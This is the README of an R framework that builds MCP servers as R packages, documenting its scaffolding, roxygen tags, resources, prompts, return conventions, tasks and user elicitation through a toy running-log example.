# `{mordew}`

<!-- badges: start -->

[![R-CMD-check](https://github.com/ThinkR-open/mordew/actions/workflows/R-CMD-check.yaml/badge.svg)](https://github.com/ThinkR-open/mordew/actions/workflows/R-CMD-check.yaml)

<!-- badges: end -->

> Build, test and ship MCP servers as R packages.

**Status: proof of concept**, not yet released. Tools are served over
stdio and HTTP, tested at three levels, and deploy to Docker and Posit
Connect. This README describes what the package does today; the
[roadmap](#roadmap-and-task-list) lists what is planned.

---

## Installation

`{mordew}` is not on CRAN: install it from GitHub.

```r
pak::pak(
  "ThinkR-open/mordew"
)
```

---

## The idea in one paragraph

`{mordew}` does for MCP servers what golem does for Shiny apps: **an MCP server
is an R package**. Each tool is an exported R function, documented with
roxygen and tested with testthat. `{mordew}` scaffolds the package, turns the
roxygen documentation into an MCP tool registry, serves that registry to
any MCP client (Claude Code, Claude Desktop, Codex, Copilot…), and provides
the testing, security and deployment conventions needed to run all this in
production. `{mordew}` does not ship a chat: a chat is a separate product,
which talks to a `{mordew}` server through MCP like any other client.

Throughout this README, the examples use `runlog`, a toy package that
answers questions about a (fake) running log: dates, types of run,
distances and durations.

```r
# create the package, with its dev/ scripts
mordew::create_mordew(
  path = "runlog"
)

# dev/02_dev.R: creates R/tool_summarise_runs.R and its test file
mordew::add_tool(
  name = "summarise_runs"
)

# dev/02_dev.R: creates R/resource_surfaces.R and its test file
mordew::add_resource(
  name = "surfaces"
)

# try the tools with a model, from the R console
mordew::run_dev(
  chat = ellmer::chat_anthropic()
)

# dev/02_dev.R: creates dev/evals.R and a CI workflow that runs it
mordew::use_evals()

# run the MCP server: stdio by default, transport = "http" for several users
runlog::run_mcp_server()
```

---

## Why

### MCP is now the standard plug

The Model Context Protocol (MCP) is the standard way to give an AI
assistant access to tools and data. Claude, ChatGPT and Copilot all
speak it.

### Validated functions instead of generated code

For data teams, the question is no longer "do we need a chat?" but "what
can the model do with our data?". Letting a model write and run arbitrary
code is powerful, but it is hard to control, to reproduce and to audit.

The alternative is to expose a **closed set of validated R functions**. The
model chooses which function to call and with which arguments; R does the
computation. Results are reproducible, tested and traceable, which is what
regulated organisations (pharma, public research) need.

### Why a framework, given that the pieces exist

Every building block already exists in R (see [Prior art](#prior-art)).
What is missing is the assembly: a convention to structure, test, secure
and deploy an MCP server as a production artefact. That is the gap golem
filled for Shiny: Shiny, testthat, roxygen and Docker all existed before
golem, and golem's contribution was "an app is a package", plus the
conventions and the path to production.

---

## What `{mordew}` is, and what it is not

`{mordew}` **is**:

- an opinionated framework where one MCP server is one R package
- scaffolding: `create_mordew()`, `add_tool()`, `add_resource()`, `add_prompt()`, `use_evals()`, `dev/` scripts
- MCP tools, resources and prompts: the rest of the specification (elicitation, tasks…) is on the [roadmap](#roadmap-and-task-list)
- a roxygen roclet that turns documentation into a registry of tools, resources and prompts
- a testing toolkit covering three levels: unit, contract, behaviour, plus security
- runtime helpers: its own thin MCP protocol layer, over stdio and HTTP, with a worker pool and limits
- deployment helpers: Docker and Posit Connect

`{mordew}` **is not**:

- an LLM client: `{mordew}` never calls a model itself, except in behavioural
  evals, which run the model through the `claude` CLI
- a chat: a chat is a separate product, an MCP client like any other
  (see [Scope: the chat is a separate product](#scope-the-chat-is-a-separate-product))
- a sandbox: OS-level isolation is documented and scaffolded, not reinvented

### Scope: the chat is a separate product

A chat that talks MCP does not depend on the server it connects to: it
works with any MCP server, written in R or not. Its concerns are those of
another product (user authentication, conversation history, choice of
model, safe rendering, scaling Shiny sessions), and its dependencies
(shiny, shinychat, ellmer) would weigh on every package built with
`{mordew}`. So `{mordew}` stops at the MCP server.

- **To try tools during development**: `mordew::run_dev()` opens an
  ellmer chat in the R console, or gives the command of a Claude Code
  session, connected to the package's MCP server (see [Development
  loop](#development-loop-run_dev)). The other ways to
  try them, with or without a model, are in [Trying the
  tools](#trying-the-tools).
- **To give users a chat**: build it as its own application, for example
  a golem app using shinychat and ellmer, that connects to the `{mordew}`
  server through MCP. Everything the server enforces (validation, limits,
  the worker pool) then applies to the chat too. The
  section [Clients we build ourselves](#clients-we-build-ourselves) lists
  what such a chat must get right.

---

## Prior art

| Project                                                                                      | What it does                                                                                                                                       | Gap `{mordew}` addresses                                                          |
| -------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------- |
| [mcptools](https://posit-dev.github.io/mcptools/) (Posit)                                    | MCP server from arbitrary R functions (ellmer tools), stdio or HTTP. MCP client for ellmer chats. Turnkey deployment documented for Posit Connect. | No project structure, no testing conventions, no deployment path outside Connect. |
| [mcpr](https://github.com/devOpifex/mcpr) (devOpifex)                                        | Roxygen roclet: `@mcp` and `@type` tags generate `inst/mcp_server.R`. Tools, resources and prompts.                                                | Generates a file, not a project framework.                                        |
| [mcpr](https://chi2labs.github.io/mcpr/index.html) (chi2labs)                                | Decorator-based MCP server, following plumber's patterns.                                                                                          | No package structure.                                                             |
| [plumber2mcp](https://github.com/armish/plumber2mcp)                 | Turns a plumber API into an MCP server.                                                                                                            | Starts from an API, not from a domain package.                                    |
| [mcplite](https://CRAN.R-project.org/package=mcplite)                        | Lightweight stdio MCP server, with OpenTelemetry spans.                                                                                            | stdio only, no production framework.                                              |
| [shinychat](https://opensource.posit.co/blog/2025-11-20_shinychat-tool-ui/) + ellmer (Posit) | Shiny chat UI wired to a model, with tool-call display.                                                                                            | A building block for a separate chat product, outside `{mordew}`'s scope.         |
| [btw](https://posit-dev.github.io/btw/) (Posit)                                              | Ready-made tools that give models context about R sessions and packages.                                                                           | Aimed at coding assistants, not at domain tools.                                  |
| [FastMCP](https://gofastmcp.com/docs) (Python)                                               | The reference framework in Python: schema, validation, authentication, deployment.                                                                 | No R equivalent.                                                                  |

The Python side carries two lessons:

1. **The framework layer has value even when the SDK exists.** According
   to [its README](https://github.com/PrefectHQ/fastmcp),
   some version of FastMCP powers 70% of MCP servers, all languages
   combined.
2. **The framework and the SDK can be one package.** FastMCP 1.0 was
   merged into the official MCP Python SDK in 2024.

---

## What makes `{mordew}` different

`{mordew}` does not try to be an MCP client: Claude, ChatGPT and Copilot
already do that well. It focuses on **industrialisation**: the model only
ever reaches R functions that are documented, typed and tested like any
package code, and the same package carries everything needed to deploy
them.

| `{mordew}` brings                                                                                      | Why it matters                                                                                      | Covered elsewhere in R?       |
| ------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------- | ----------------------------- |
| **Package convention**: `create_mordew()`, `add_tool()`, `dev/` scripts                                | An MCP server is developed, versioned, reviewed and installed like any package.                     | No                            |
| **Three-level testing**: the function, the MCP contract, the model's behaviour                         | Proves that the tool computes correctly, is exposed correctly, and is called correctly.             | Level 1 only                  |
| **Production without Posit Connect**: Dockerfile, a shared token, multi-user, asynchronous execution | Production R often runs in containers, outside Posit Connect, and must serve several users at once. | No, it has to be done by hand |
| **Return conventions**: data frame → table, plot → image, errors the model can act on                  | Keeps the model's context small and answers usable.                                                 | No                            |
| **Restricted client configurations** (`mcp_client_config()`)                                           | Generates the most restricted setup each client allows, and says when it is only partial.           | No                            |

---

## Architecture

### Who calls whom

The MCP server never calls the model, and the model never calls the
server either. A model only produces text: when it wants a tool, its
answer contains a request ("call `summarise_runs` with
`year = 2025`"). The **client** (Claude Code,
ellmer, a chat app…) reads that request, calls the MCP server, and sends
the result back to the model.

```mermaid
sequenceDiagram
  participant U as User
  participant C as MCP client
  participant M as Model (API)
  participant S as mordew server (R)
  C->>S: tools/list
  S-->>C: tool definitions
  U->>C: question
  C->>M: question + tool definitions
  M-->>C: "call summarise_runs(2025)"
  C->>S: tools/call summarise_runs
  S-->>C: result of the R function
  C->>M: tool result
  M-->>C: final answer, or another tool call
  C-->>U: answer
```

This has three consequences for `{mordew}`:

- **The server never sees the model.** It has no API key, no prompt and
  no conversation: only tool calls and their arguments. The model and the
  system prompt belong to the client.
- **The model has no network access to the server.** Everything goes
  through the client, which is what lets a client restrict the tools.
- **Arguments are untrusted input.** The server cannot know where a
  request comes from, or whether the model was manipulated.

### From package to server

```mermaid
flowchart LR
  subgraph pkg["Your R package"]
    F["R/: one function per tool"]
    X["roxygen: descriptions + types"]
    T["tests/: unit, contract, evals"]
  end
  pkg -- "roclet" --> REG["Tool registry<br/>declarative R lists"]
  REG --> SRV["MCP server<br/>mordew, stdio or HTTP"]
  SRV --> EXT["MCP clients<br/>Claude Code, Claude Desktop, Codex, Copilot"]
  SRV --> CHAT["A separate chat app<br/>an MCP client, outside mordew"]
```

The **tool registry** is the centre of the design. It is generated once
from roxygen and served through a single MCP server to every client. A
chat application is one of those clients, built and deployed separately.
The registry is declarative data, committed and reviewed; everything
that executes — the server loop, validation, serialisation — is imported
from `{mordew}` at runtime, so a fix reaches deployed servers through an
update, not a regeneration.

### Anatomy of a `{mordew}` package

What `create_mordew()`, `add_tool()`, `add_resource()`, `add_prompt()`,
`use_evals()`, `add_dockerfile()` and `add_connect()` generate:

```
runlog/
├── DESCRIPTION
├── NAMESPACE
├── R/
│   ├── tool_summarise_runs.R    # one file per tool
│   ├── resource_surfaces.R      # one file per resource
│   ├── prompt_review_run.R      # one file per prompt
│   ├── run.R                    # run_mcp_server()
│   └── mordew_registry.R        # generated by the roclet, do not edit
├── inst/
│   └── mordew/
│       ├── instructions.md      # server instructions sent to clients
│       └── prompts/
│           └── review_run.md    # text of a prompt
├── tests/
│   ├── testthat.R
│   └── testthat/
│       ├── test-tool_summarise_runs.R  # unit, schema snapshot, extreme arguments
│       ├── test-resource_surfaces.R    # unit, read through a client
│       ├── test-prompt_review_run.R    # unit, got through a client
│       └── test-check_tools.R          # no call that can run code
├── dev/
│   ├── 01_start.R
│   ├── 02_dev.R
│   ├── 03_deploy.R
│   └── evals.R                  # behavioural evals, not run by R CMD check
├── .github/workflows/evals.yaml # runs dev/evals.R, started by hand
├── Dockerfile
└── _server.yml                  # Posit Connect
```

### Writing a tool

A tool is a regular exported function. Its roxygen block is both the R
documentation and the MCP definition.

```r
#' Year summary
#'
#' Returns the totals of one year for each type of run: number of runs,
#' distance (km) and duration (hours). For month by month totals, use
#' summarise_runs_by_month.
#'
#' @param year Four-digit year.
#'
#' @mcpTool
#' @mcpType year type_integer(min = 2024, max = 2025)
#' @mcpReturns table
#' @mcpReadOnly
#' @mcpClosedWorld
#' @export
summarise_runs <- function(
  year
) {
  # validated computation on the runs dataset lives here
}
```

Tag specification. Tag names are camelCase, as roxygen2's own
(`@inheritParams`): roxygen2 cuts a tag name at `_`, `.` or `-`.

| Tag                               | Role                                                                                                                                                                       |
| --------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `@mcpTool [name]`                 | Exposes the function as a tool. The name defaults to the function's; it must be 1 to 128 characters among `A-Z a-z 0-9 _ - .`.                                             |
| `@mcpType <param> <expression>`   | The parameter's type, as an R expression (see below). Required for every parameter; naming a parameter the function does not have is an error.                             |
| `@mcpReturns <kind>`              | Required: `text`, `table`, `image`, `json` or `content`; drives serialisation.                                                                                             |
| `@mcpOutput <expression>`         | A `type_object()` sent as the `outputSchema`; needs `@mcpReturns json`. The result, checked against it, is sent as `structuredContent` and as JSON text.                   |
| `@mcpIcon <src> [options]`        | Icons for clients: an http, https or data URI, then `mimeType=`, `sizes=` (`48x48,96x96` or `any`) and `theme=` (`light` or `dark`). One tag per icon.                     |
| `@mcpTask <optional\|required>`   | `optional` or `required`: the tool runs as a task when the client asks (2025-11-25) or supports tasks (2026-07-28), or only as one, in a background R process (see below). |
| `@mcpReadOnly`                    | `readOnlyHint: true`: the tool does not modify its environment.                                                                                                            |
| `@mcpNonDestructive`              | `destructiveHint: false`. Redundant next to `@mcpReadOnly`, which already implies it.                                                                                      |
| `@mcpIdempotent`                  | `idempotentHint: true`: a second call with the same arguments has no further effect. Redundant next to `@mcpReadOnly`, which already implies it.                           |
| `@mcpClosedWorld`                 | `openWorldHint: false`: the tool does not reach external entities.                                                                                                         |
| `@mcpLimit rows <n>`              | Maximum number of rows a `table` returns, and an error on any other kind; the default is 50. `run_mcp_server(timeout = )` caps the duration of every call.             |
| `@mcpConfirm <message>`           | Before the tool runs, the server asks the user `<message>`, where `{param}` stands for an argument of the model; the tool runs only if the user accepts (see below).  |
| `@mcpElicit <param>`              | The user, not the model, gives the parameter: it leaves the schema the model sees and goes in the form of `@mcpConfirm`, which it needs. One tag per parameter.        |

**Annotations err on the side of caution.** A tool without annotation
tags sends no annotations, and clients apply the MCP defaults: it may
modify and destroy, is not safe to call twice, and reaches the outside
world. The tags only declare what is safe, so a forgotten tag makes a
client ask for confirmation more often, never less.

A tag whose content is structured takes an R expression, never a grammar
of its own: the roclet parses and evaluates it in a prepared environment
where `{mordew}`'s type constructors are attached. They exist only there:
`{mordew}` does not export them, and the registry holds plain R lists, so
a deployed server does not depend on ellmer. An expression stays
recursive where JSON Schema is (arrays of objects, where a flat grammar
breaks down).

The constructors follow ellmer's API and add the constraints ellmer types
lack (checked with ellmer 0.3.2: `description` and `required` only); they
can be proposed to ellmer.

| Constructor                                                                  | JSON Schema 2020-12                                                                  |
| ---------------------------------------------------------------------------- | ------------------------------------------------------------------------------------ |
| `type_string(pattern = NULL, format = NULL, min_length = NULL, max_length = NULL)` | `string`, with `pattern`, `format` (`email`, `uri`, `date`, `date-time`), `minLength` and `maxLength` |
| `type_integer(min = NULL, max = NULL)`                                       | `integer`, with `minimum` and `maximum`                                              |
| `type_number(min = NULL, max = NULL)`                                        | `number`, with `minimum` and `maximum`                                               |
| `type_boolean()`                                                             | `boolean`                                                                            |
| `type_enum(values, titles = NULL)`                                           | `string`, with `enum`, or `oneOf` with a title for each value                         |
| `type_array(items, min_items = NULL, max_items = NULL)`                      | `array` of `items`, with `minItems` and `maxItems`; titled choices as `anyOf`         |
| `type_object(...)`                                                           | `object` with the named fields                                                       |

Every constructor also takes `required = TRUE` and `description = NULL`
(`.required` and `.description` for `type_object()`, as in ellmer).
`required = FALSE` matches a parameter that has a default value in the
function's signature, and only that: the roclet fails on any mismatch. A
parameter's description comes from its `@param`, which the roclet
requires; `description` only describes nested types (array items, object
fields). The tool's `inputSchema` is a `type_object()` of the parameters,
in the order of the signature: one property per parameter, the required
ones listed in `required`. Every `type_object()` sets
`additionalProperties: false`, so fields it does not describe are
rejected, at every level.

The server validates the arguments against this schema, then converts
them before calling the function, so a type always reaches the tool as
the same R type: an `integer` becomes an R integer, a `number` a double,
an array of scalars a vector of their type (an empty array included, as
`character(0)` for strings), an object a named list, and an array of
objects or arrays a list. An integer beyond R's integer range is
rejected rather than turned into `NA`.

Single-word tags (`@mcpReturns table`, `@mcpReadOnly`) stay words: one
word from a closed set is not a language.

The roxygen title becomes the tool's `title`, shown to users; the
description becomes its `description`, read by the model; and each
`@param` becomes a parameter description. Roxygen sends the paragraphs
after the description to `@details`: they stay in the R help, and the
model never reads them. **These texts are prompts**: they should say when
to use the tool, when not to, and give units and formats. The roclet
stops on a tool without title or description, and on `@mcpTool` on an
object that is not a function.

### Writing a resource

A resource is data that the client reads by its URI and adds to the
context: the user or the client application picks it, the model does
not call it. A resource is a function without arguments, tagged with its
URI. `add_resource("surfaces")` creates `R/resource_surfaces.R` and its
test file, with the URI `<package>://surfaces`. Once written, a
resource looks like this:

```r
#' Surfaces
#'
#' The surfaces a run can be on, one per line.
#'
#' @mcpResource runlog://surfaces
surfaces <- function() {
  c(
    "road",
    "trail",
    "track"
  )
}
```

The roclet writes it in `mordew_resources`, keyed by its URI, next to
the tool registry; `@mcpIcon` gives it icons, as it does a tool or a
prompt. The roxygen title becomes the resource's `title`, the
description its `description`, and the function's name its `name`. The
roclet stops on a resource without title or description, on
`@mcpResource` on an object that is not a function, and on two resources
with the same URI.

Each read calls the function. As a tool does, a resource declares what
it returns with `@mcpReturns`, `text` by default, and its value is
converted as a tool's is (see [Return conventions](#return-conventions)),
under a MIME type:

| `@mcpReturns`    | Sent as                                           |
| ---------------- | ------------------------------------------------- |
| `text` (default) | `text/plain` text, one element per line           |
| `table`          | `text/markdown` text, the first 50 rows           |
| `json`           | `application/json` text                           |
| `image`          | `image/png` blob, base64                          |

A function that fails, or that returns anything else than what it
declares, gets a JSON-RPC error -32603 with the message; an unknown URI
gets -32002, with the URI in `data.uri`. Over HTTP, the workers read the resources, as they run the
tools.

A URI with variables, such as `runlog://runs/{year}`, makes a resource
template, which clients list with `resources/templates/list` instead of
`resources/list`. Its variables are `{name}`, the simple ones of RFC
6570, and they must be the arguments of the function, none for a URI
without variables: the roclet stops otherwise. Reading
`runlog://runs/2024` calls `runs(year = "2024")`: each variable takes
one segment of the URI, without `/`, as a string kept as it is in the
URI, percent-encoding included. A resource with that exact URI is read
first. The value comes from the client: check it in the function.

A client follows a resource with `resources/subscribe` and its URI, the
URI of a resource or one that a template matches, until
`resources/unsubscribe`. A function of the package that changes the data
behind a resource calls `mordew::notify_resource_updated(uri)`: the
worker sends it to the front, which sends
`notifications/resources/updated` to every session subscribed to that
exact URI, whoever made the change, and the client reads the resource
again. The subscriptions are kept for the stdio connection or the HTTP
session: a request without a session gets -32603, an unknown URI
-32002. Over HTTP, the notification goes on the stream that the client
opens with a GET (see [Connecting external
clients](#connecting-external-clients)), and a session without one does
not get it. The server sees no change made outside its functions, such
as a file edited by hand. Outside a server, `notify_resource_updated()`
only checks its argument.

### Writing a prompt

A prompt is a message prepared by the server, which the user picks in
the client, such as a slash command, and the client sends to the model:
the model does not call it. A prompt is a function tagged `@mcpPrompt`
that returns a character vector, sent as one `user` text message, one
element per line, or a list of blocks made by the `content_*()`
functions (see [Return conventions](#return-conventions)), sent as one
`user` message per block, such as an image then a question on it. `add_prompt("review_run")` creates
`R/prompt_review_run.R`, a function that reads its text from
`inst/mordew/prompts/review_run.md`, and its test file. With an argument,
a prompt looks like this:

```r
#' Review a run
#'
#' Asks the model for a review of one run.
#'
#' @param run_id ID of the run.
#' @mcpPrompt
review_run <- function(run_id) {
  paste(
    "Review the run",
    run_id,
    "of my log: pace, elevation gain and surface."
  )
}
```

The roclet writes it in `mordew_prompts`, keyed by its name, with its
title, description and arguments: each argument needs an `@param`, its
description, and is required when it has no default value. Arguments
always come as strings, as MCP sends them: an unknown or missing
argument, or one that is not a string, gets a JSON-RPC error -32602,
as an unknown prompt does; a function that fails, or returns neither a
character vector nor a list of blocks, gets -32603. Over HTTP, the workers get the prompts,
as they run the tools.

`@mcpComplete run_id complete_run_ids` links an argument to
`complete_run_ids(value, context)`, a function of the package that
suggests its values: clients call it through `completion/complete` while
the user types. It gets `value`, the text typed so far, and `context`, a
named list of the arguments already filled, empty when the client sends
none, and returns the suggestions as a character vector. The first 100
are sent, with their total; an argument without `@mcpComplete` gets
none, and a context that is not strings by name gets -32602. The server
answers at most `run_mcp_server(completions = )` completion requests per
second, 10 by default, as the specification asks: the others get a
"retry later" error -32603 without calling the function. The
specification leaves to this function sorting by relevance, fuzzy
matching, and keeping sensitive values out of the suggestions. The same tag completes a
variable of a resource template, such as `@mcpComplete year
complete_years` for `runlog://runs/{year}`. The roclet stops on an
`@mcpComplete` that names no argument of the prompt or variable of the
template.

Claude Code lists each prompt as a slash command and passes its
arguments separated by spaces, so an argument cannot hold a space there.
Its documentation mentions neither completion nor resource templates
(checked on 2026-11-28).

### Writing a server in a script

A server can also be an R script rather than a package: it ends with
`mcp_server()`, which gathers tools, resources and prompts declared with
`mcp_tool()`, `mcp_resource()` and `mcp_prompt()`. Each takes a name, the
function, a title, a description, the descriptions of the arguments, and
the same roxygen tags a package uses, written as text, so the same checks
apply:

```r
runs <- read.csv("runs.csv")

mordew::mcp_server(
  "runlog",
  "1.0.0",
  "Answers questions about a running log.",
  tools = list(
    mordew::mcp_tool(
      "longest_runs",
      function(n) utils::head(runs[order(-runs$distance_km), ], n),
      "Longest runs",
      "Returns the n longest runs, longest first.",
      params = c(n = "Number of runs, from 1 to 50."),
      tags = c("@mcpType n type_integer(min = 1, max = 50)", "@mcpReturns table")
    )
  )
)
```

`run_mcp_server("server.R")` serves it, over stdio or HTTP, and
`call_tool(package = "server.R")` calls its tools in tests. The front and
each worker source the script once, from its folder, so a tool sees what
the script defines before it, such as `runs` above. `mcp_server()` also
takes the `title`, `description` and `website_url` of the server, which a
package takes from its DESCRIPTION, and its `icons`, which a package
takes from the `@mcpIcon` tags of the roxygen block that documents
`"_PACKAGE"`; clients get them in `serverInfo`.

### Return conventions

| R value                   | Sent to the model as                                                         |
| ------------------------- | ---------------------------------------------------------------------------- |
| `character`               | text content, one element per line                                           |
| `data.frame`              | markdown table with dimensions, truncated to `@mcpLimit rows` (default 50)   |
| `ggplot` or recorded plot | PNG image content, 800×600 at 96 dpi                                         |
| `list`                    | JSON                                                                         |
| list of `content_*()`     | the blocks as they are, with `@mcpReturns content`                           |
| condition (error)         | an `isError` result with a message the model can act on                      |

A value that does not match the tool's `@mcpReturns` comes back as an
`isError` result naming the declared kind and the received one.

With `@mcpReturns content`, a tool returns a list of blocks made by
`content_text()`, `content_image()` (a plot or an image file),
`content_audio()` (an audio file, base64), `content_resource_link()` (a
link to a resource the client can read) and `content_resource()` (a
resource embedded as text or as a blob), each with optional
`content_annotations()`: its audience (`"user"`, `"assistant"` or both),
its priority from 0 to 1 and its last change. A resource cannot return
`content`.

With `@mcpTask optional`, a client may run the tool as a task, as the
specification's tasks utility, still experimental in 2025-11-25, defines
it; with `@mcpTask required`, it must, and a call without task gets
-32601. The server answers a call with a task at once, with the task's
ID, drawn from a cryptographically secure generator, and runs the call
in a background R process: a worker of the pool, which the task holds
until it ends, so that the tool calls wait in the queue rather than
behind it. The client follows
it with `tasks/get`, gets its result with `tasks/result`, which waits
for the end of the task, and stops it with `tasks/cancel`. A task keeps
its result for the time to live the client asks, at most an hour; at
most `run_mcp_server(tasks = )` tasks run at once, 8 by default, and
the server answers at most `task_requests = ` task requests per second,
20 by default. A task belongs to the HTTP session that created it, or to
the stdio client: another session gets "Task not found", and
`tasks/list` lists the tasks of the session, oldest first, by pages of
100, with the ID of the last task as cursor. Without a session, a task
is reached by its ID alone, and `tasks/list` gets -32603, since it would
show the tasks of every client without a session. When the worker of a
task ends, or stops after `tasks/cancel`, the server sends the session
that created it `notifications/tasks/status`, with the task as
`tasks/get` shows it: a line over stdio, an event of the stream of the
GET over HTTP (see [Connecting external
clients](#connecting-external-clients)). A 2025-11-25 task never asks
for input (`input_required`): a tool that asks the user does it before
the task starts. `call_tool()` runs as a task a
tool that requires one, or any tool with `task = TRUE`.

A tool, a resource, a prompt or a completion function tells the user
how far it got with `mordew::report_progress(progress, total, message)`:
when the client asked for the progress of the call (a `progressToken` in
`_meta`), the worker sends it to the front, which sends the client a
`notifications/progress` with that token: a line over stdio, an event
of the SSE stream that the answer to the POST becomes over HTTP.
`progress` must increase at each call; the server sends at most ten
notifications per second for a call, and none after its answer. A task
sends its progress until it ends, with its ID in
`_meta["io.modelcontextprotocol/related-task"]`, as its logs: a line
over stdio, an event of the stream of the GET over HTTP, which a client
without that stream does not get. Outside a server, or when the client did not ask,
`report_progress()` only checks its arguments.

**Tracing.** A client may send an OpenTelemetry trace context in the
`_meta` of a request: `traceparent`, `tracestate` and `baggage`.
`mordew::trace_context()` gives it to the function that runs, which can
make it the parent of its own spans, with
`otel::extract_http_context(mordew::trace_context())`, or send it on to
the services it calls. `{mordew}` creates no span itself.

**Logging.** `mordew::log_message(data, level, logger)` sends the client
a `notifications/message` while a tool, a resource, a prompt or a
completion function runs. `data` is a string, a number, a logical or a
list; `level` one of the eight syslog levels, from `debug` to
`emergency`; `logger` the name of the package unless another is given.
The client gets the level it set with `logging/setLevel` and above,
`info` and above until it sets one. The level is kept for the stdio
connection or for the HTTP session, and a `logging/setLevel` without a
session gets -32603. A 2026-07-28 request gets logs only when it
carries a level in `_meta["io.modelcontextprotocol/logLevel"]`, at that
level and above, and an unknown level gets -32602. Messages travel like progress, at most ten per
second for a call and none after its answer. The server sends only what
`log_message()` sends, and removes control characters from its text: a
message must hold no secret, no personal data and no internal detail
that would help an attack. Outside a server, `log_message()` only checks
its arguments.

**Asking the user.** `@mcpConfirm Delete run {run_id}?` makes the server
ask the user before the tool runs, through the client (an
`elicitation/create` request, in form mode), with the arguments of the
model in the message; each `@mcpElicit <param>` adds a field to that
form, which the user fills instead of the model: the parameter leaves the
schema the model sees, and its default value in the signature becomes
the default of the field. A field takes a string (with a `format`, a
length), a number, an integer, a boolean, or choices (`type_enum()`,
titled or not, or an array of them for several; `enum_names = TRUE`
writes the titles in the deprecated `enumNames` rather than `oneOf`, for
the clients that read only it). The server checks the
answer against the form, then runs the tool with it; when the user
declines or dismisses the question, or the answer does not fit, the tool
does not run and the model gets an `isError` result saying why. A client
that did not declare elicitation, or a request without session over
HTTP, gets such a result at once. A cancellation of the call cancels its
question, and only the client that was asked can answer it. Over HTTP,
the question is an event of the SSE stream of the tool call, and the
answer comes in a POST of its own, accepted with 202. A tool that runs as
a task asks before the task starts.

A form must never ask for a password, an API key, a token or a payment:
the specification forbids it. For those, the tool calls
`elicit_url(url, message, id)`, which ends the call with the error
-32042: the client offers the user to open the page, where the package
takes what it needs, out of the client, and the client calls again. The
page must check that the user who opens it is the one who made the call.
A client that cannot open a page gets an error saying so instead. Over
HTTP, the session keeps the ID of the elicitation, and once the user is
done, the server of the page can send `{"elicitationId": "<id>"}` in a
POST to `/elicitation/complete`, with the token if the MCP server has
one: the client that got that ID, and no other, gets
`notifications/elicitation/complete` on the stream of its GET, so it
can call again by itself. The POST gets 200, 404 for an ID that no
session holds or that was already completed, and 400 without an ID.
Over stdio, the server has no port for that POST, and sends no such
notification.
`call_tool(answer = )` answers the questions of a tool in tests: a named
list of fields, `list()` to confirm, `"decline"` or `"cancel"`.

**Asking the model of the client.** `@mcpSample summary Summarise run
{run_id} in one sentence.` makes the server ask the model of the client
for a text before the tool runs (a `sampling/createMessage` request, of
1000 tokens at most), with the arguments of the model in the message;
the text goes to the `summary` parameter, a string that leaves the
schema the model sees. A tool asks the model or the user, not both. When
the client refuses, or the model answers without text, the tool does not
run and the model gets an `isError` result saying why; a client that did
not declare sampling gets such a result at once, and a 2026-07-28 one
gets -32021. In tests, `call_tool(sample = )` answers with the text it
is given.

**Asking the client while the function runs.** `mordew::ask()` asks the
client while a tool, a resource or a prompt runs. It takes named
requests, made by `input_form()` (a form for the user, its fields made by
the exported `type_*()` functions), `input_sample()` (a text from the
model of the client) and `input_roots()` (the roots of the client), and
returns the answers of the client by name:

```r
pick_shoes <- function(run_id) {
  answers <- mordew::ask(
    shoes = mordew::input_form(
      "Which shoes did you wear?",
      model = mordew::type_string()
    )
  )
  paste("Run", run_id, "in", answers$shoes$content$model)
}
```

While one answer is missing, the call stops: the server sends the client
the requests not answered yet, and runs the function again from the
start once it has them, so the code before `ask()` runs once per round
and must not change anything. A 2026-07-28 client gets them in an
`input_required` result, with the answers so far in `requestState`,
signed with HMAC-SHA256: a retry with a `requestState` the server did
not give for that method and that name or URI gets -32602. The key is
`MORDEW_STATE_KEY`, or a random one per process. A 2025-11-25 client gets
each request as `elicitation/create`, `sampling/createMessage` or
`roots/list`, and the server runs the function again with the answers.
`can_ask()` tells whether the client declared what a request needs; a
request it did not declare gets -32021 for 2026-07-28 and an `isError`
result for 2025-11-25. A completion cannot ask. A task of a 2026-07-28
client that asks waits in `input_required`, its requests in the
`inputRequests` of `tasks/get`, until `tasks/update` has answered them
all, then runs the tool again with the answers; a task of a 2025-11-25
client that asks fails. In tests, `call_tool()`, `get_prompt()` and
`read_resource()` answer every form with `answer`, every text of the
model with `sample` and the roots with `roots`, a character vector of
URIs; a client given none of them declares none of these capabilities.

A client that no longer needs an answer sends `notifications/cancelled`
with the ID of its request: the server takes the call out of the queue,
or stops the worker running it, which then serves the next call, and
sends no answer; over HTTP, the POST gets an empty SSE stream. It writes
the reason on stderr. It ignores a cancellation of a request it does not
know or has answered, of a request from another client or without a
session, and of a call that runs as a task, which `tasks/cancel` stops.
A worker that ignores the interrupt (compiled code) keeps running the
call, as at its timeout.

With `@mcpOutput type_object(runs = type_integer())`, a `json` tool
declares the structure of its result: `tools/list` sends it as the
tool's `outputSchema`, and each result goes out as `structuredContent`
and, for the clients that do not read it, as the same JSON in a text
block. A result that does not match the schema comes back as an
`isError` result naming the field: the server never sends structured
content that breaks its schema.

`@mcpSchema list(...)` adds JSON Schema 2020-12 keywords to the root of
the input schema of a tool, such as `$schema`, `$defs`, `allOf`, `anyOf`,
or `if`, `then` and `else`. The client gets them as they are; the server
checks the arguments against what the `@mcpType` tags describe, not
against these keywords. They cannot set `type`, `properties`, `required`
or `additionalProperties`, which the `@mcpType` tags write.

The server catches errors along the whole call: argument validation, the
tool itself, then serialisation, since a ggplot only fails when printed.
Each one comes back as an `isError` result.

### MCP specification coverage

`{mordew}` speaks the **2025-11-25 revision** of the specification,
which is what clients send today (see [Design
decisions](#design-decisions)). It handles `initialize`, `ping`,
`tools/list`, `tools/call`, `resources/list`, `resources/templates/list`,
`resources/read`, `prompts/list`, `prompts/get`,
`resources/subscribe`, `resources/unsubscribe`, `completion/complete`
and `logging/setLevel`.

| Feature                    | What it is                                                            | In `{mordew}`                                    |
| -------------------------- | --------------------------------------------------------------------- | ------------------------------------------------ |
| Tools                      | Functions the model calls                                             | One R function per tool                          |
| Tool title and annotations | Display name, read-only, destructive, idempotent, open-world hints    | roxygen title and annotation tags                |
| Resources                  | Data the client reads by URI and adds to the context                  | One R function per resource or URI template      |
| Resource subscriptions     | Notifications when a resource the client follows changes              | `notify_resource_updated()`                      |
| Prompts                    | Messages the user picks, which the client sends to the model          | One R function per prompt, text or `content_*()` |
| Completion                 | Suggestions for prompt arguments and URI template variables           | `@mcpComplete` and a function of the package     |
